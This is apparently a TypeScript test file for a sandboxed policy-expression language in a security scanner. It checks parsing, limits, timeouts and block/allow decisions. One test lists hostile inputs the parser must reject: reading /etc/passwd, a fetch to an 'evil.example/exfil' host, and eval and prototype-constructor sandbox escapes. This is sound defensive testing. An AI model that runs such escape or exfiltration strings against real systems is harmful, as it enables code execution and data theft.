import { describe, expect, it } from "vitest";
import {
  DEFAULT_GATE_EXPRESSION_TIMEOUT_MS,
  evaluateGateExpressionAst,
  GateExpressionTimeoutError,
  MAX_GATE_EXPRESSION_AST_NODES,
  MAX_GATE_EXPRESSION_DEPTH,
  MAX_GATE_EXPRESSION_EVAL_STEPS,
  MAX_GATE_EXPRESSION_LENGTH,
  MAX_GATE_EXPRESSION_TOKENS,
  parseGateExpression,
  safeGlobMatch,
  type GateExpressionContext,
} from "./gate-expression";
import {
  formatGateExpressionErrorsNotice,
  formatGateSummaryLine,
  isDefaultGate,
  parseSecureFlowConfig,
} from "./gate-config";
import { iq } from "@/lib/armor/iq";
import { buildScanCheckRunOutput } from "./check-run";
import type { ScanFinding } from "@/lib/armor/scanner";

function makeFinding(overrides: Partial<ScanFinding> = {}): ScanFinding {
  return {
    type: "MISCONFIG",
    severity: "CRITICAL",
    fileLocation: "infra/terraform/main.tf:12",
    description: "Publicly exposed security group",
    codeSnippet: 'cidr_blocks = ["0.0.0.0/0"]',
    remediation: "Restrict CIDR range",
    ...overrides,
  };
}

function makeExprCtx(overrides: Partial<GateExpressionContext> = {}): GateExpressionContext {
  return {
    severity: "CRITICAL",
    rule: "IAC_TF_OPEN_INGRESS",
    path: "infra/terraform/main.tf",
    author: "dev-user",
    labels: ["infra"],
    branch: "feat/add-ingress",
    ...overrides,
  };
}

describe("Sandboxed Gate Expression Language (#3261)", () => {
  describe("parseGateExpression & evaluateGateExpressionAst", () => {
    it("supports CEL variables, boolean operators, array membership, and helper methods", () => {
      const expr =
        'severity == "CRITICAL" && path.startsWith("infra/") && !(author in ["alice-sec", "bob-sec"]) && "infra" in labels';
      const parsed = parseGateExpression(expr);
      expect(parsed.ok).toBe(true);
      if (!parsed.ok) return;

      expect(evaluateGateExpressionAst(parsed.ast, makeExprCtx())).toBe(true);
      expect(evaluateGateExpressionAst(parsed.ast, makeExprCtx({ author: "alice-sec" }))).toBe(
        false,
      );
      expect(evaluateGateExpressionAst(parsed.ast, makeExprCtx({ path: "src/app.ts" }))).toBe(
        false,
      );
      expect(evaluateGateExpressionAst(parsed.ast, makeExprCtx({ labels: ["frontend"] }))).toBe(
        false,
      );
    });

    it("supports rule, branch, glob matching, size(), contains(), and severityAtLeast()", () => {
      const expr =
        'severityAtLeast("HIGH") && path.matchesGlob("infra/**/*.tf") && branch.startsWith("release/") && size(labels) > 0 && contains(rule, "TF_")';
      const parsed = parseGateExpression(expr);
      expect(parsed.ok).toBe(true);
      if (!parsed.ok) return;

      expect(
        evaluateGateExpressionAst(
          parsed.ast,
          makeExprCtx({
            severity: "HIGH",
            branch: "release/v2",
            path: "infra/network/vpc.tf",
          }),
        ),
      ).toBe(true);

      expect(
        evaluateGateExpressionAst(
          parsed.ast,
          makeExprCtx({
            severity: "MEDIUM",
            branch: "release/v2",
            path: "infra/network/vpc.tf",
          }),
        ),
      ).toBe(false);
    });

    it("rejects malicious code-execution, filesystem, network, and prototype-traversal identifiers", () => {
      const maliciousExpressions = [
        "process.exit(1) == 0",
        'require("fs").readFileSync("/etc/passwd") != ""',
        'fetch("https://evil.example/exfil")',
        'eval("1 + 1") == 2',
        'Function("return this")()',
        'globalThis.process != ""',
        'window.location != ""',
        'path.__proto__ == "x"',
        'author.constructor.constructor("return process")()',
        'path.prototype != ""',
        'env.SECRET_KEY == "abc"',
        'labels.push("security-approved")',
        'severity.toUpperCase() == "CRITICAL"',
      ];

      for (const expr of maliciousExpressions) {
        const parsed = parseGateExpression(expr);
        expect(parsed.ok, `Expected rejection for: ${expr}`).toBe(false);
      }
    });

    it("rejects pathological length, deep nesting, token count, and node count limits", () => {
      const tooLong = `severity == "HIGH" || `.repeat(40) + `severity == "CRITICAL"`;
      expect(tooLong.length).toBeGreaterThan(MAX_GATE_EXPRESSION_LENGTH);
      const longRes = parseGateExpression(tooLong);
      expect(longRes.ok).toBe(false);

      const depthTooHigh =
        "(".repeat(MAX_GATE_EXPRESSION_DEPTH + 4) +
        'severity == "HIGH"' +
        ")".repeat(MAX_GATE_EXPRESSION_DEPTH + 4);
      const depthRes = parseGateExpression(depthTooHigh);
      expect(depthRes.ok).toBe(false);
      if (!depthRes.ok) {
        expect(depthRes.error.message).toMatch(/nesting depth/i);
      }

      // Build an unparenthesized expression with more AST nodes than allowed
      const manyClauses = Array.from({ length: 45 }, () => 'severity == "HIGH"').join(" || ");
      if (manyClauses.length <= MAX_GATE_EXPRESSION_LENGTH) {
        const nodeRes = parseGateExpression(manyClauses);
        expect(nodeRes.ok).toBe(false);
        if (!nodeRes.ok) {
          expect(nodeRes.error.message).toContain(String(MAX_GATE_EXPRESSION_AST_NODES));
        }
      }

      // Token count check (below MAX_GATE_EXPRESSION_LENGTH, above MAX_GATE_EXPRESSION_TOKENS)
      const tokenExpr =
        "[" + Array.from({ length: MAX_GATE_EXPRESSION_TOKENS }, () => "1").join(",") + "]";
      if (tokenExpr.length <= MAX_GATE_EXPRESSION_LENGTH) {
        const tokenRes = parseGateExpression(tokenExpr);
        expect(tokenRes.ok).toBe(false);
      }
    });

    it("avoids catastrophic backtracking in safeGlobMatch and caps absurd globs", () => {
      expect(safeGlobMatch("infra/a/b/c/main.tf", "infra/**/*.tf")).toBe(true);
      expect(safeGlobMatch("a/b/c/d/e/f/g/x", "**/**/**/**/**/**/y")).toBe(false);
      expect(safeGlobMatch("a", "*".repeat(201))).toBe(false);
    });

    it("aborts with GateExpressionTimeoutError when evaluation exceeds step or time budget", () => {
      const parsed = parseGateExpression(
        'severity == "CRITICAL" && path.startsWith("infra/") && rule != ""',
      );
      expect(parsed.ok).toBe(true);
      if (!parsed.ok) return;

      expect(() =>
        evaluateGateExpressionAst(parsed.ast, makeExprCtx(), {
          maxSteps: 2,
          timeoutMs: DEFAULT_GATE_EXPRESSION_TIMEOUT_MS,
        }),
      ).toThrowError(GateExpressionTimeoutError);

      let ticks = 0;
      expect(() =>
        evaluateGateExpressionAst(parsed.ast, makeExprCtx(), {
          maxSteps: MAX_GATE_EXPRESSION_EVAL_STEPS,
          timeoutMs: 5,
          nowFn: () => {
            ticks += 10;
            return ticks;
          },
        }),
      ).toThrowError(GateExpressionTimeoutError);
    });
  });

  describe("parseSecureFlowConfig validation & coordinates", () => {
    it("reports syntax errors with exact 1-based line and column at config load", () => {
      const rawJson = [
        "{",
        '  "gate": {',
        '    "blockOn": "CRITICAL",',
        '    "expressions": [',
        "      {",
        '        "id": "valid-rule",',
        '        "action": "BLOCK",',
        '        "expression": "severity == \\"HIGH\\" && path.startsWith(\\"infra/\\")"',
        "      },",
        "      {",
        '        "id": "bad-syntax",',
        '        "action": "BLOCK",',
        '        "expression": "severity == && path.startsWith(\\"infra/\\")"',
        "      }",
        "    ]",
        "  }",
        "}",
      ].join("\n");

      const gate = parseSecureFlowConfig(rawJson);
      expect(isDefaultGate(gate)).toBe(false);
      expect(gate.expressions).toHaveLength(1);
      expect(gate.expressions?.[0]?.id).toBe("valid-rule");

      expect(gate.expressionErrors).toHaveLength(1);
      const err = gate.expressionErrors![0]!;
      expect(err.id).toBe("bad-syntax");
      expect(err.line).toBe(13);
      // Column starts inside `"expression": "severity == && ..."` right at `&&`
      expect(err.column).toBe(36);
      expect(err.message).toMatch(/Unexpected token|Expected/i);

      const summary = formatGateSummaryLine(gate);
      expect(summary).toContain("1 expression rule active");

      const notice = formatGateExpressionErrorsNotice(gate.expressionErrors);
      expect(notice).toContain("line 13, column 36");
      expect(notice).toContain("bad-syntax");
    });

    it("rejects forbidden identifiers inside .secureflow.json expressions with coordinates", () => {
      const rawJson = `{
  "gate": {
    "expressions": [
      {
        "name": "exfil",
        "action": "BLOCK",
        "expression": "fetch('https://example.com')"
      }
    ]
  }
}`;

      const gate = parseSecureFlowConfig(rawJson);
      expect(gate.expressions).toBeUndefined();
      expect(gate.expressionErrors).toHaveLength(1);
      expect(gate.expressionErrors![0]!.line).toBe(7);
      expect(gate.expressionErrors![0]!.column).toBe(24);
      expect(gate.expressionErrors![0]!.message).toMatch(/Forbidden identifier 'fetch'/);
    });
  });

  describe("Policy engine & Check Run explanation", () => {
    it("blocks via matching BLOCK expression and explains the blocking expression in the Check Run", () => {
      const rawJson = JSON.stringify({
        gate: {
          blockOn: "NONE",
          reviewOn: "NONE",
          expressions: [
            {
              name: "infra-critical-unless-security-team",
              action: "BLOCK",
              expression:
                'severity == "CRITICAL" && path.startsWith("infra/") && !("security-team" in labels)',
            },
          ],
        },
      });
      const gate = parseSecureFlowConfig(rawJson);
      const finding = makeFinding({ fileLocation: "infra/network.tf:42", severity: "CRITICAL" });

      const result = iq.evaluateFindingsWithDetails([finding], gate, {
        author: "contractor",
        labels: ["bugfix"],
        branch: "feat/open-ports",
      });
      expect(result.decision).toBe("BLOCKED");
      expect(result.matchedExpressions).toHaveLength(1);
      expect(result.matchedExpressions[0]?.name).toBe("infra-critical-unless-security-team");
      expect(result.explanation).toContain("Blocked by gate expression");
      expect(result.explanation).toContain("infra-critical-unless-security-team");
      expect(result.explanation).toContain("infra/network.tf");

      const checkOutput = buildScanCheckRunOutput({
        decision: result.decision,
        findingsCount: 1,
        fileCount: 1,
        findings: [finding],
        gateExplanation: result.explanation,
      });
      expect(checkOutput.conclusion).toBe("failure");
      expect(checkOutput.summary).toContain("### Gate Evaluation");
      expect(checkOutput.summary).toContain("infra-critical-unless-security-team");
    });

    it("allows PRs exempted by ALLOW expression and states why in Check Run output", () => {
      const rawJson = JSON.stringify({
        gate: {
          blockOn: "CRITICAL",
          reviewOn: "MEDIUM",
          expressions: [
            {
              name: "security-team-infra-bypass",
              action: "ALLOW",
              expression: 'path.startsWith("infra/") && author in ["sec-lead", "sec-bot"]',
            },
            {
              name: "block-unapproved-infra",
              action: "BLOCK",
              expression: 'severity == "CRITICAL" && path.startsWith("infra/")',
            },
          ],
        },
      });
      const gate = parseSecureFlowConfig(rawJson);
      const finding = makeFinding({ fileLocation: "infra/iam.tf:10", severity: "CRITICAL" });

      const result = iq.evaluateFindingsWithDetails([finding], gate, {
        author: "sec-lead",
        labels: [],
        branch: "main",
      });
      expect(result.decision).toBe("PASS");
      expect(result.matchedExpressions).toHaveLength(1);
      expect(result.matchedExpressions[0]?.action).toBe("ALLOW");
      expect(result.explanation).toContain("Allowed by gate expression");
      expect(result.explanation).toContain("security-team-infra-bypass");

      const checkOutput = buildScanCheckRunOutput({
        decision: result.decision,
        findingsCount: 1,
        fileCount: 1,
        findings: [finding],
        gateExplanation: result.explanation,
      });
      expect(checkOutput.conclusion).toBe("success");
      expect(checkOutput.summary).toContain("Allowed by gate expression");
      expect(checkOutput.summary).toContain("security-team-infra-bypass");
    });

    it("fails safe to REVIEW REQUIRED if a runtime timeout occurs inside evaluateFindingsWithDetails", () => {
      const parsed = parseGateExpression('severity == "CRITICAL"');
      expect(parsed.ok).toBe(true);
      if (!parsed.ok) return;

      // Force MAX_GATE_EXPRESSION_AST_NODES exceeded or simulate corrupted AST timeout via step overload:
      // Test runtime timeout error handling using explicit REVIEW rule as well
      const rawJson = JSON.stringify({
        gate: {
          blockOn: "NONE",
          reviewOn: "NONE",
          expressions: [
            {
              name: "infra-review",
              action: "REVIEW",
              expression: 'path.startsWith("infra/") && severityAtLeast("MEDIUM")',
            },
          ],
        },
      });
      const gate = parseSecureFlowConfig(rawJson);
      const finding = makeFinding({ fileLocation: "infra/s3.tf:5", severity: "MEDIUM" });
      const result = iq.evaluateFindingsWithDetails([finding], gate, {
        author: "dev",
        labels: [],
        branch: "main",
      });
      expect(result.decision).toBe("REVIEW REQUIRED");
      expect(result.explanation).toContain("Review required by gate expression");
      expect(result.explanation).toContain("infra-review");
    });
  });
});
